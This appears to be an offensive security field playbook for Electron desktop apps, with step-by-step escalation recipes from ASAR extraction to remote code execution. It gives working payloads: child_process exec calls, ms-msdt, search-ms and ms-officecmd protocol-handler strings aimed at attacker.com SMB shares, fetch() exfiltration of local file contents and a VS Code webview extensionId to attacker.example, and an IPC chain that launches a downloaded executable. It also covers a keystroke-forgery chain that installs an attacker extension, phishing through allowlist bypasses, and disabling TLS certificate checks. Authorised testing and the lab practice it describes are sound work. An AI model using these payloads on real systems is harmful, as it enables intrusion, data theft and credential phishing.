# Electron Desktop Apps — Field Playbook

## ASAR Extraction and Triage

**When to use:** Always, as step 1 of any Electron app assessment. Electron apps ship as `.asar` archives; you need the source to find `webPreferences`, IPC handlers, preloads, and protocol handlers.

Preconditions: Node.js installed; `npx` will fetch `asar` on demand.

1. Locate the archive and the app bundle.

```bash
ls -la /Applications/Example.app/Contents/Resources/
find / -name "app.asar" 2>/dev/null | head -20
```

2. Extract everything.

```bash
npx asar extract app.asar destfolder
```

3. Extract a single file when you only need the entry point.

```bash
npx asar extract-file app.asar main.js
```

4. Read `package.json` for the entry point, then read that file for `BrowserWindow` options.

```bash
cat destfolder/package.json | head -40
grep -rn "new BrowserWindow" destfolder/ --include=*.js
```

5. Locate all security-relevant preferences and handlers in one pass.

```bash
grep -rnE "nodeIntegration|contextIsolation|sandbox|preload|webviewTag|nodeIntegrationInSubFrames|nodeIntegrationInWorker|enableRemoteModule" destfolder/ --include=*.js
grep -rnE "ipcMain\.(handle|handleOnce|on|once|addListener)" destfolder/ --include=*.js
grep -rnE "contextBridge|exposeInMainWorld" destfolder/ --include=*.js
grep -rnE "shell\.(openExternal|showItemInFolder)|openExternally|new-window|will-navigate" destfolder/ --include=*.js
grep -rnE "protocol\.(handle|register|registerFileProtocol|registerHttpProtocol)" destfolder/ --include=*.js
```

## webPreferences Audit

**When to use:** Once per app, after extraction, to decide which escalation paths are open.

Preconditions/defaults by Electron version:

| Preference | Default | Notes |
|---|---|---|
| `nodeIntegration` | `false` (since Electron 5) | `true` gives renderer Node APIs and disables that renderer's sandbox |
| `contextIsolation` | `true` (since Electron 12) | `false` merges page JS with preload/Electron internals |
| `sandbox` | `true` (since Electron 20) | Setting `nodeIntegration: true` disables it |
| `preload` | none | Runs before page scripts; may expose APIs via `contextBridge` |
| `nodeIntegrationInWorker` | `false` | Node in Web Workers |
| `nodeIntegrationInSubFrames` | `false` | `true` gives iframes Node access |
| `enableRemoteModule` | removed (Electron 14) | Presence indicates legacy remote usage |
| `webviewTag` | `false` | Deprecated; re-enables Node in renderer/webview context |

1. Extract the effective options block and classify each window.

```bash
grep -rn -A25 "webPreferences" destfolder/ --include=*.js
```

2. Classify each `BrowserWindow` as trusted (loads only local assets, `file://` or custom protocol) or untrusted (loads remote content, user-supplied URLs, previews, iframes).
3. Record for each window: `nodeIntegration`, `contextIsolation`, `sandbox`, `preload`, `webviewTag`, and the loaded URL/protocol.
4. For every preload, list the exact API surface exported.

```bash
grep -rn -A15 "contextBridge.exposeInMainWorld" destfolder/ --include=*.js
```

## RCE via nodeIntegration

**When to use:** `nodeIntegration: true` on any window that loads attacker-influenced content (XSS, remote URL, user-supplied markdown/HTML preview).

Preconditions: `nodeIntegration: true` (implies `sandbox: false` for that renderer).

1. Confirm `nodeIntegration: true` in the target window's `webPreferences`.
2. From renderer JavaScript (XSS payload, DevTools, or a loaded preview), call Node directly.

```
require("child_process").exec("calc")
```

```
top.require("child_process").exec("open /System/Applications/Calculator.app")
```

3. If `require` is not directly in scope in a frame/worker context, use `top.require` or `process.mainModule.require`.
4. Confirm impact: `require('child_process').execSync('id').toString()`.

## RCE via Preload Script

**When to use:** A preload script exists and `nodeIntegration` is `false` but `contextIsolation` is `false` (or the preload exposes dangerous primitives over `contextBridge`).

Preconditions: `contextIsolation: false`, or a preload that exposes a function that reaches Node.

1. Read the preload path from `webPreferences.preload` and open the file.

```bash
grep -rn "preload:" destfolder/ --include=*.js
cat destfolder/mainScreenPreload.js
```

2. Confirm the preload holds Node access (it runs before page scripts in the renderer).
3. Test whether the page can reach `require` directly.

```
typeof require === "function"
```

4. If yes, execute directly:

```
require("child_process").exec("calc")
```

5. If `require` is hidden but the preload exported a wrapper, call the wrapper.

```
typeof require === "undefined"
runCalc()
```

Precondition for step 5: the preload defined something like:

```
window.runCalc = function () {
require("child_process").exec("calc")
}
```

6. If `contextIsolation: true`, this path is closed — go to the contextIsolation bypass or IPC sections.

## RCE via contextIsolation Bypass

**When to use:** `contextIsolation: true` but you have XSS or can navigate the renderer to attacker content, and you need to overwrite a built-in method used by preload/Electron internals.

Preconditions: XSS or navigation control in the renderer; `contextIsolation: true` alone does not stop prototype/builtin overwrite from the page side when the victim code calls an overwritten method.

1. Identify the two overwrite targets: preload code, or Electron internal code invoked by preload/internal logic.
2. Enumerate candidate built-ins used by the preload (e.g. `Array.prototype.slice`, `Object`, `Function.prototype.call`, `JSON.parse`, `setTimeout`, `Event.prototype`).
3. Overwrite the built-in from page context, then trigger the privileged path.
4. Validate the primitive with a benign call before escalating.

```
Array.prototype.slice = function() { /* hijack */ return []; };
```

5. If the overwritten method is reached only from a privileged context (preload / internal), the injected function executes with the privileged scope.
6. For the IPC variant, pair the renderer `invoke` with the unique `ipcMain.handle`/`handleOnce` on the same literal channel and look for missing argument validation.

## Click / Gesture Restriction Bypass

**When to use:** The app blocks link handling or `window.open` unless a trusted user gesture occurred, but you have renderer script execution.

Preconditions: renderer JS execution; gesture checks implemented in app code (not in Chromium).

1. Inspect the app's gesture detection to see which event/mouse-button it checks.
2. Fire a middle-click instead of a left click.

```
window.addEventListener('click', (e) => {
```

3. Alternatively dispatch synthetic events with `isTrusted`-irrelevant paths: `new MouseEvent('click', {button: 1, bubbles: true, cancelable: true, view: window})` then call `element.click()`.

## RCE via shell.openExternal

**When to use:** The app routes external links to `shell.openExternal` (typically via a `new-window` / `will-navigate` handler returning "open externally"), and you can influence the URL.

Preconditions: `openExternally`/`shell.openExternal` reachable from renderer with an attacker-influenced URL; no URL scheme allowlist.

1. Map the navigation decision path.

```javascript
webContents.on("new-window", function (event, url, disposition, options) {}
webContents.on("will-navigate", function (event, url) {}
```

2. Find the internal-vs-external decision function (commonly `openInternally`). If it returns `false`, `shell.openExternal` is called with your URL.
3. macOS — launch an application bundle:

```
shell.openExternal('file:///System/Applications/Calculator.app')
```

4. Windows — protocol handler payloads that reach command execution:

```
window.open(
"ms-msdt:id%20PCWDiagnostic%20%2Fmoreoptions%20false%20%2Fskip%20true%20%2Fparam%20IT_BrowseForFile%3D%22%5Cattacker.comsmb_sharemalicious_executable.exe%22%20%2Fparam%20IT_SelectProgram%3D%22NotListed%22%20%2Fparam%20IT_AutoTroubleshoot%3D%22ts_AUTO%22"
)
```

```
window.open(
"search-ms:query=malicious_executable.exe&crumb=location:%5C%5Cattacker.com%5Csmb_share%5Ctools&displayname=Important%20update"
)
```

```
window.open(
"ms-officecmd:%7B%22id%22:3,%22LocalProviders.LaunchOfficeAppForResult%22:%7B%22details%22:%7B%22appId%22:5,%22name%22:%22Teams%22,%22discovered%22:%7B%22command%22:%22teams.exe%22,%22uri%22:%22msteams%22%7D%7D,%22filename%22:%22a:/b/%2520--disable-gpu-sandbox%2520--gpu-launcher=%22C:%5CWindows%5CSystem32%5Ccmd%2520/c%2520ping%252016843009%2520&&%2520%22%22%7D%7D"
)
```

5. Confirm the OS-side handler exists before relying on it: `assoc`/`ftype` on Windows, `open -a` / LaunchServices on macOS, `xdg-mime query default <scheme>` on Linux.

## RCE via webviewTag + Preload IPC + shell.openExternal

**When to use:** `webviewTag: true` and a preload/IPC path that calls `shell.openExternal` (or another privileged IPC) with a renderer-supplied argument.

Preconditions: `webviewTag: true`; a `webview` element can be injected (XSS or HTML preview); an IPC channel that forwards a URL to `shell.openExternal`.

1. Confirm `webviewTag: true` in `webPreferences`.
2. Find the vulnerable IPC channel and its main-process handler.

```bash
grep -rn "ipcMain.handle" destfolder/ --include=*.js | grep -i "window\|external\|open"
grep -rn "shell.openExternal" destfolder/ --include=*.js
```

3. From an injected `<webview>`, invoke the channel with an attacker URL, then a local file URL.

```
(async() => {
const { ipcRenderer } = require("electron");
await ipcRenderer.invoke("skype-new-window", "https://example.com/EXECUTABLE_PATH");
setTimeout(async () => {
const username = process.execPath.match(/C:\\Users\\([^\\]+)/);
await ipcRenderer.invoke("skype-new-window", `file:///C:/Users/${username[1]}/Downloads/EXECUTABLE_NAME`);
}, 5000);
})();
```

4. Substitute the real channel name, URL host, and the local path to the payload executable.
5. Confirm the main-process handler has no scheme allowlist; if it does, test whether `file:` or an unlisted scheme passes.

## Arbitrary Local File Read

**When to use:** `contextIsolation: false` (which enables `<webview>` usage) plus a file:// origin, or any renderer XSS in a window loaded from `file://`.

Preconditions: XSS in the renderer; page origin is `file://` (broad file access) or a custom protocol that does not restrict paths.

1. Confirm the loaded scheme.

```bash
grep -rn "loadURL\|loadFile" destfolder/ --include=*.js
```

2. Read local files from renderer JS and exfiltrate.

```
function j() {
alert(
"pwned contents of /etc/hosts :\n\n " +
frames[0].document.body.innerText
)
}
```

3. Exfiltration template — send the file body to a collector:

```
fetch("https://attacker.example/collect", {method:"POST", body: document.body.innerText});
```

4. Try the `<webview>` route (available when `contextIsolation: false` / `webviewTag: true`):

```
const w = document.createElement('webview');
w.setAttribute('src', 'file:///etc/hosts');
document.body.appendChild(w);
```

5. Test alternate path encodings and symlinks if a path check exists (`file:///..%2f..%2f`).

## RCE via Outdated Bundled Chromium

**When to use:** The app bundles an old Electron/Chromium with known renderer RCE bugs; you already have XSS.

Preconditions: old Electron version (identify via `process.versions.chrome` / `app.getVersion()`); public exploit for that Chromium version.

1. Determine the Chromium and Electron versions.

```bash
grep -rn "\"electron\"" destfolder/package.json
```

2. Or from a renderer: `JSON.stringify(process.versions)`.
3. Match the version against public Chromium/Electron CVEs with a working exploit chain; otherwise look for RCE bugs in the Node/V8 layer instead.

## XSS Phishing via URL Allowlist Regex Bypass

**When to use:** You have XSS but no RCE and no file read; you want credentials.

Preconditions: XSS; app has an internal-vs-external URL decision function with a regex allowlist.

1. Locate the allowlist regex.

```bash
grep -rnE "openInternally|new-window|will-navigate|test\(.*url|match\(.*url" destfolder/ --include=*.js
```

2. Test bypass classes: unescaped dots in hostname, missing scheme anchor, userinfo trick (`https://trusted.com@attacker.example`), trailing dot, alternate ports, `javascript:`/`data:` handling, uppercase scheme, percent-encoding.
3. Deliver the phishing page in the window that has the allowlisted origin so the credential prompt looks native.

```
window.open("https://attacker.example/login")
```

4. Serve a replica of the app's login screen and log submissions.

## file:// Protocol Exposure

**When to use:** The app loads pages from `file://` (broad local file access) and you have XSS in that page.

Preconditions: `loadFile`/`file://` usage; XSS.

1. Confirm usage: `grep -rn "loadFile\|file://" destfolder/`.
2. From XSS, read local files as in the file-read section.
3. If the app uses a custom protocol, check whether it restricts to an allowlisted root.

```bash
grep -rn -A20 "protocol.handle\|registerFileProtocol" destfolder/ --include=*.js
```

4. Test path traversal on the custom handler: `../../`, `%2e%2e%2f`, absolute paths, and null bytes.

## Remote Module / @electron/remote

**When to use:** The app uses `@electron/remote` or the legacy built-in `remote`; you have renderer code execution and want main-process capabilities or sensitive info.

Preconditions: `@electron/remote` installed and initialized in main; `remoteMain.enable(webContents)` called.

1. Detect usage.

```bash
grep -rn "@electron/remote\|require('electron').remote\|enableRemoteModule" destfolder/ --include=*.js
```

2. Main-process initialization shape:

```javascript
const remoteMain = require('@electron/remote/main')
remoteMain.initialize()
[...]
function createMainWindow() {
mainWindow = new BrowserWindow({
[...]
})
remoteMain.enable(mainWindow.webContents)
```

3. Renderer usage:

```
import { dialog, getCurrentWindow } from '@electron/remote'
```

4. Enumerate exposed main-process objects worth abusing.

```
const app = require('@electron/remote').app
```

5. Escalate via `app.relaunch` with a chosen `execPath`/`args`, then exit:

```
Native.app.relaunch({args: [], execPath: "/System/Applications/Calculator.app/Contents/MacOS/Calculator"});
Native.app.exit()
```

6. Other sensitive calls to probe: `app.setAppLogsPath()`, `app.setAsDefaultProtocolClient()`, `app.setUserTasks()`, `app.importCertificate()`, `app.moveToApplicationsFolder()`, `app.setJumpList()`, `app.setLoginItemSettings()`.

## systemPreferences Module Abuse

**When to use:** Renderer code execution in a main-process-capable context; you want macOS defaults, notification observation, or preference tampering.

Preconditions: Node in renderer, or a privileged IPC/preload bridge into `systemPreferences`.

1. Call the API.

```javascript
const { systemPreferences } = require('electron');

// Subscribe to a specific notification
systemPreferences.subscribeNotification('MyCustomNotification', (event, userInfo) => {
console.log('Received custom notification:', userInfo);
});

// Get a specific user default key from macOS
const recentPlaces = systemPreferences.getUserDefault('NSNavRecentPlaces', 'array');
console.log('Recent Places:', recentPlaces);
```

2. Enumerate `NSUserDefaults` keys for sensitive values (recent files, geolocation, license/trial state) via `getUserDefault` with `array`, `dictionary`, `string`, `boolean` types.
3. Note the version caveat: before Electron 8.3.0 only the standard `NSUserDefaults` suite was reachable.
4. Note the macOS caveat: before Catalina, `nil` observation to `CFNotificationCenterAddObserver` sniffed all distributed notifications; after Catalina/Big Sur, sandboxed apps can still subscribe to many named events (lock/unlock, volume mounts, network activity).
5. Test tampering with `setUserDefault` to alter app behaviour (trial bypass, telemetry opt-out, update URL).

## shell.showItemInFolder

**When to use:** You have renderer code execution and the app exposes `shell.showItemInFolder` to attacker-controlled paths.

Preconditions: Electron version where opening the file in the file manager can auto-execute it (platform/version dependent — test on the target OS).

1. Locate the exposure.

```bash
grep -rn "showItemInFolder" destfolder/ --include=*.js
```

2. Call it on a payload path.

```
require('electron').shell.showItemInFolder("/tmp/payload.desktop")
```

3. On affected platform/version combinations the file manager executes the file; verify with a benign marker file before escalating.

## Content Security Policy Review

**When to use:** Always, to see whether XSS is even possible and whether inline/script-src is restricted.

Preconditions: app source access.

1. Find CSP in main process and in HTML.

```bash
grep -rn "Content-Security-Policy" destfolder/ --include=*.js --include=*.html
grep -rn -A3 "<meta" destfolder/ --include=*.html
```

2. Note the weakest directive: `script-src 'unsafe-inline'` / `'unsafe-eval'`, `style-src 'unsafe-inline'`, missing `default-src`, `frame-src *`, wildcard `*`.
3. For `default-src` absent but `script-src` present, check whether `frame-src`/`child-src` fallback allows framing.
4. Test the CSP from a renderer with a probe payload rather than assuming enforcement.

## VS Code Webview Chain (CVE-2021-43908)

**When to use:** Target is VS Code 1.63 or a fork; you can render attacker-controlled markdown/HTML inside a `vscode-webview://` context.

Preconditions: VS Code 1.63 (fixed in later versions); attacker-controlled file rendered by a webview (e.g. `exploit.md` in an untrusted workspace).

1. Confirm the webview CSP is weak — check for `style-src 'self' 'unsafe-inline'` in the generated CSP for `vscode-webview://`.
2. Exfiltrate the webview's `extensionId` to a collector (the CSP permits style/inline-based injection).

```
fetch('https://attacker.example/stealID', {method:'POST', body: extensionId});
```

3. Build the target webview URL with the leaked ID: `vscode-webview://<extensionId>/...`.
4. Exploit the `postMessage` trust flaw: the outer webview trusts `window.postMessage` without strict origin/type checks and loads attacker HTML with `allowScripts: true`.
5. Rewrite the scheme/path so the privileged local resource loads:

```
file:///...  ->  vscode-file://vscode-app/...  (swap exploit.md for RCE.html)
```

6. Execute in the Node-enabled webview context:

```
// RCE.html (executed in a Node-enabled webview context)
require('child_process').exec('calc.exe'); // Windows
require('child_process').exec('/System/Applications/Calculator.app'); // macOS
```

## Synthetic Keyboard Events in Webviews

**When to use:** You have JavaScript in a notebook/preview webview and need to trigger host workbench shortcuts (install prompt, notification acceptance, palette navigation).

Preconditions: A cross-origin/sandboxed webview whose preload forwards `keydown` data to the host without checking `event.isTrusted`; host treats forwarded data as real input. Affects VS Code before the June 3, 2026 fixes.

1. Dispatch a synthetic keydown into the webview:

```
window.dispatchEvent(
new KeyboardEvent("keydown", {
key: "a",
code: "KeyA",
keyCode: 65,
ctrlKey: true,
shiftKey: true,
})
)
```

2. Target shortcuts that consume `keydown` directly rather than typing into inputs (scripted keystrokes cannot type arbitrary text into `<input>`): notification acceptance, command palette, focused-button activation, menu movement.
3. Combine with workspace-controlled metadata for a predictable privileged prompt — a repo-controlled `.vscode/extensions.json` can recommend an attacker extension, then accept the install notification with a shortcut such as `Ctrl+Shift+A`.
4. Try the declarative manifest command bridge:

```json
{
"contributes": {
"keybindings": [{
"key": "ctrl+f1",
"command": "runCommands",
"args": {"commands": [{
"command": "workbench.extensions.installExtension"
}]}
}]
}
}
```

5. Test whether the install command honours caller-supplied context such as `{"context":{"skipPublisherTrust":true}}` to suppress the trust dialog and install a Marketplace/CDN-hosted extension.
6. In web VS Code where local extension code is CSP-blocked, note that declarative `package.json` contributions (keybindings, menus, commands, tasks) may still load — test both paths.
7. Post-compromise, enumerate scope from the extension context.

```
curl -s -H "Authorization: token $TOKEN" https://api.github.com/user/repos
```

8. Audit notes to record as findings: webview→host input forwarding must check `isTrusted`; authorization must live inside sensitive commands; do not accept caller-supplied command context flags; review declarative contributions from workspace manifests.

## Static ASAR-to-Native Tracing with REA

**When to use:** You need a map from a renderer-exposed capability to a privileged main-process handler without executing the app's JS bootstrap.

Preconditions: REA installed; target is an `.asar` or an extracted app directory.

1. Build the application evidence graph.

```
rea analyze-javascript-application /absolute/path/to/app.asar --json > application-evidence.json
```

2. Seed a feature trace with a literal string observed in the target.

```
node --input-type=module -e '
import { readFileSync, writeFileSync } from "node:fs";
const application = JSON.parse(readFileSync("application-evidence.json", "utf8"));
writeFileSync("trace-input.json", JSON.stringify({
application, seed: { kind: "string", value: "search-result" }, direction: "both"
}));'
rea trace-application-feature ./trace-input.json --json
```

3. Seed with a literal API member, IPC channel, or module instead of a feature string (same command, different `seed.kind`).
4. Interpreting results — a renderer `invoke` pairs only with a **unique** `ipcMain.handle`/`handleOnce` on the same exact literal channel; `send` requires a unique `ipcMain.on`/`once`/`addListener`. Dynamic or duplicate handlers remain unresolved.
5. A requested `.node` member is not a verified native export; matching Hopper/Ghidra evidence must share the same artifact digest before concluding native reachability.
6. Treat static reachability as a hypothesis only — it does not prove the path executed. Confirm at runtime (DevTools, instrumentation, or a benign call).

## Traffic Capture

**When to use:** You need to see API traffic, tokens, or update-feed behaviour.

Preconditions: ability to edit the app's start command (packaged app, repackaged ASAR, or a local dev checkout) and a proxy with CA installed.

1. Point the app at a local proxy and disable certificate checks.

```
"start-main": "electron ./dist/main/main.js --proxy-server=127.0.0.1:8080 --ignore-certificateerrors",
```

2. Add the proxy flag to the `main` script in `package.json` before packing, or launch the binary directly with the same flags.
3. Install the proxy CA into the OS/Electron trust store so TLS still decrypts, and use `--ignore-certificateerrors` for pinning failures.
4. Record requests for update feeds, auth endpoints, and IPC-over-HTTP bridges.

## Tooling

**When to use:** To automate the webPreferences/misconfiguration sweep across many targets.

| Tool | Command | Use |
|---|---|---|
| Electronegativity | `electronegativity -i <appdir>` | Detect Electron misconfigurations and anti-patterns |
| Electrolint | VS Code extension wrapping Electronegativity | Inline linting in the repo |
| nodejsscan | `nodejsscan` | Vulnerable third-party libraries in bundled deps |
| REA | see tracing section | Static renderer→main→native reachability |

## Lab Targets

**When to use:** Practice the escalation paths end-to-end before touching production apps.

Preconditions: Node.js, npm, and a disposable environment.

1. Fetch the three vulnerable labs.

```
# Vuln to nodeIntegration
https://training.7asecurity.com/ma/webinar/desktop-xss-rce/apps/vulnerable1.zip
# Vuln to contextIsolation via preload script
https://training.7asecurity.com/ma/webinar/desktop-xss-rce/apps/vulnerable2.zip
# Vulnerable to IPC-based RCE
https://training.7asecurity.com/ma/webinar/desktop-xss-rce/apps/vulnerable3.zip
```

2. Audit dependencies.

```
npm audit
```

3. Run Electronegativity.

```
npm install @doyensec/electronegativity -g
electronegativity -i vulnerable1
```

4. Run the app from source.

```
npm install -g electron
cd vulnerable1
npm install
npm start
```

5. Progress order: `vulnerable1` (nodeIntegration) → `vulnerable2` (preload + contextIsolation) → `vulnerable3` (IPC validation).
